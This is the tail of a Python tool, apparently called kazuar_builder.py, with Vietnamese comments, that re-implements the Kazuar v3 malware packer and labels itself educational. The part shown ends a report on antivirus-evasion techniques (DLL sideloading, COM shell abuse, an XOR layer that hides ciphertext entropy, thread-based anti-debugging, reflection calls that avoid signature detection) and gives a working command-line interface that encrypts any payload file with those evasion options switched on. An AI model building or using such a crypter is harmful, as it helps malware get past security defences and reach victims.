  Re-implement:  Builder tao metadata mo ta DLL target + functions
  Flag:          --dll-sideloading enable/disable

[E5] COM Shell Abuse
  Ky thuat goc:  ShellWindowComFolderCreate POC
  Y nghia:       Tao folder qua COM IShellDispatch -> explorer.exe la
                 process thuc hien -> hanh vi "hop phap" tu goc nhin AV
  Hieu qua:      Tranh bi hook CreateDirectory/CreateFile boi AV
  Re-implement:  Builder tao metadata mo ta COM abuse flow
  Flag:          --com-abuse enable/disable

[E6] Native XOR Layer
  Ky thuat goc:  Three-key running XOR trong hpbprndiLOC.dll
  Y nghia:       Boc AES ciphertext bang 1 lop XOR -> thay doi entropy
                 profile cua file. AV khong nhan dien do la ciphertext.
  Hieu qua:      Lam cham static analysis, an cau truc that cua data
  Re-implement:  native_xor_three_key() boc ngoai AES output
  Flag:          --native-xor enable/disable

[E7] Thread Execution
  Ky thuat goc:  CreateThread trong EeseOleAscaUtcent
  Y nghia:       Payload chay tren thread rieng, debugger phai attach
                 dung thread moi thay duoc. Main thread van hoat dong
                 binh thuong.
  Hieu qua:      Anti-debug + fault isolation
  Re-implement:  Metadata chi dinh entry class + method + thread config
  Flag:          --thread-execution enable/disable

[E8] Reflection-based API Calls
  Ky thuat goc:  VegeAtjovePprongpe wrapper class
  Y nghia:       Moi API .NET duoc goi gian tiep qua Reflection:
                 Type.GetType(ten) -> CreateInstance -> Invoke
                 AV khong thay direct call den API nhay cam.
  Hieu qua:      Tranh static detection cua AV signature-based
  Lien quan:     Ho tro cho E1 (XOR String Obfuscation)
                 Ten API bi XOR -> giai ma -> goi qua Reflection


4. BUILDER SCRIPT — CACH SU DUNG
----------------------------------

  # Mac dinh (chi AES encrypt):
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "2337973361"

  # Bat tat ca evasion:
  python kazuar_builder.py -i payload.bin -o packed.bin --evasion enable

  # Bat tung flag rieng le:
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "myseed" \\
      --anti-tamper enable \\
      --machine-binding enable \\
      --native-xor enable \\
      --string-obfuscation enable

  # Giai ma:
  python kazuar_builder.py -i packed.bin -o unpacked.bin --seed "myseed" -m decrypt

  # Xem report nay:
  python kazuar_builder.py --report


5. MAPPING CODE
----------------

  C# Class (obfuscated)      | Chuc nang               | Python function
  ---------------------------+-------------------------+------------------------
  SetelpSvonseluee           | PRF constants           | GLOBAL_KEY, C1, C2, C3
  GenermprveVennoli           | PRF keystream           | prf_keystream()
  OpanduplldGessegeq          | XOR decrypt string      | xor_decrypt_string()
  CorrypanEncalle              | XOR encrypt wrapper     | xor_encrypt_string()
  WingmitDiokonem             | SHA256 -> Key           | derive_key()
  StcmbecconRssbjecti         | MD5 -> IV               | derive_iv()
  SertyRetsSiss               | AES setup               | aes_cbc_encrypt/decrypt()
  GaldpadngiPoro              | Encrypt pipeline        | encrypt_payload()
  EeseOleAscaUtcent           | Entry point + evasion   | build_payload()
  hpbprndiLOC.dll (native)   | XOR layer               | native_xor_three_key()

================================================================================
"""
    print(report)


# ============================================================================
# PHAN 9: CLI
# ============================================================================

def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 Builder — Educational Re-implementation (Yeu cau 2)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Vi du:
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "2337973361"
  python kazuar_builder.py -i payload.bin -o packed.bin --evasion enable
  python kazuar_builder.py -i packed.bin -o unpacked.bin -m decrypt --seed "2337973361"
  python kazuar_builder.py --report"""
    )

    parser.add_argument("-i", "--input", type=str)
    parser.add_argument("-o", "--output", type=str)
    parser.add_argument("-s", "--seed", type=str, default="2337973361")
    parser.add_argument("-m", "--mode", choices=["encrypt", "decrypt"], default="encrypt")

    parser.add_argument("--evasion", choices=["enable", "disable"],
                        help="Bat/tat TAT CA evasion features")

    parser.add_argument("--xor-obfuscation", choices=["enable", "disable"], default="disable",
                        help="XOR obfuscate header (che giau magic bytes)")
    parser.add_argument("--anti-tamper", choices=["enable", "disable"], default="disable",
                        help="SHA256 integrity check (chong sua doi file)")
    parser.add_argument("--machine-binding", choices=["enable", "disable"], default="disable",
                        help="Ghep machine info vao seed (chi decrypt tren may goc)")
    parser.add_argument("--string-obfuscation", choices=["enable", "disable"], default="disable",
                        help="XOR encrypt ten API (giong CorrypanEncalle)")
    parser.add_argument("--native-xor", choices=["enable", "disable"], default="disable",
                        help="Them lop XOR boc ngoai AES (giong hpbprndiLOC.dll)")
    parser.add_argument("--dll-sideloading", choices=["enable", "disable"], default="disable",
                        help="Tao metadata DLL sideloading")
    parser.add_argument("--com-abuse", choices=["enable", "disable"], default="disable",
                        help="Tao metadata COM Shell folder abuse")
    parser.add_argument("--thread-execution", choices=["enable", "disable"], default="disable",
                        help="Danh dau payload chay tren thread rieng")

    parser.add_argument("--report", action="store_true",
                        help="In bao cao chi tiet flow Kazuar v3 + evasion analysis")

    args = parser.parse_args()

    if args.report:
        print_report()
        return

    if not args.input or not args.output:
        parser.error("-i/--input va -o/--output la bat buoc (tru khi dung --report)")

    # Parse flags
    xor_obf = args.xor_obfuscation == "enable"
    anti_tamp = args.anti_tamper == "enable"
    machine_bind = args.machine_binding == "enable"
    string_obf = args.string_obfuscation == "enable"
    native_xor = args.native_xor == "enable"
    dll_sideload = args.dll_sideloading == "enable"
    com_abuse = args.com_abuse == "enable"
    thread_exec = args.thread_execution == "enable"

    if args.evasion:
        flag = args.evasion == "enable"
        xor_obf = anti_tamp = machine_bind = flag
        string_obf = native_xor = flag
        dll_sideload = com_abuse = thread_exec = flag

    if not os.path.isfile(args.input):
        print(f"[!] Khong tim thay: {args.input}")
        sys.exit(1)

    with open(args.input, "rb") as f:
        input_data = f.read()

    # In thong tin
    print(f"[*] Mode: {args.mode}")
    print(f"[*] Input: {args.input} ({len(input_data)} bytes)")
    print(f"[*] Seed: \"{args.seed}\"")
    print(f"[*] Evasion flags:")
    print(f"      xor_obfuscation:   {'ON' if xor_obf else 'OFF'}")
    print(f"      anti_tamper:       {'ON' if anti_tamp else 'OFF'}")
    print(f"      machine_binding:   {'ON' if machine_bind else 'OFF'}")
    print(f"      string_obfuscation:{'ON' if string_obf else 'OFF'}")
    print(f"      native_xor:        {'ON' if native_xor else 'OFF'}")
    print(f"      dll_sideloading:   {'ON' if dll_sideload else 'OFF'}")
    print(f"      com_abuse:         {'ON' if com_abuse else 'OFF'}")
    print(f"      thread_execution:  {'ON' if thread_exec else 'OFF'}")
    print()

    if args.mode == "encrypt":
        output_data, metadata = build_payload(
            input_data, args.seed,
            xor_obfuscation=xor_obf,
            anti_tamper=anti_tamp,
            machine_binding=machine_bind,
            string_obfuscation=string_obf,
            native_xor=native_xor,
            dll_sideloading=dll_sideload,
            com_abuse=com_abuse,
            thread_execution=thread_exec,
        )

        with open(args.output, "wb") as f:
            f.write(output_data)

        # Luu metadata
        meta_path = args.output + ".meta.json"
        with open(meta_path, "w", encoding="utf-8") as f:
            json.dump(metadata, f, indent=2, ensure_ascii=False)

        ratio = len(output_data) / len(input_data) * 100 if input_data else 0
        print(f"\n[+] Encrypted: {len(input_data)} -> {len(output_data)} bytes ({ratio:.1f}%)")
        print(f"[+] Saved: {args.output}")
        print(f"[+] Metadata: {meta_path}")

    else:
        output_data = extract_payload(
            input_data, args.seed,
            machine_binding=machine_bind,
        )

        with open(args.output, "wb") as f:
            f.write(output_data)

        print(f"\n[+] Decrypted: {len(input_data)} -> {len(output_data)} bytes")
        print(f"[+] Saved: {args.output}")


if __name__ == "__main__":
    main()
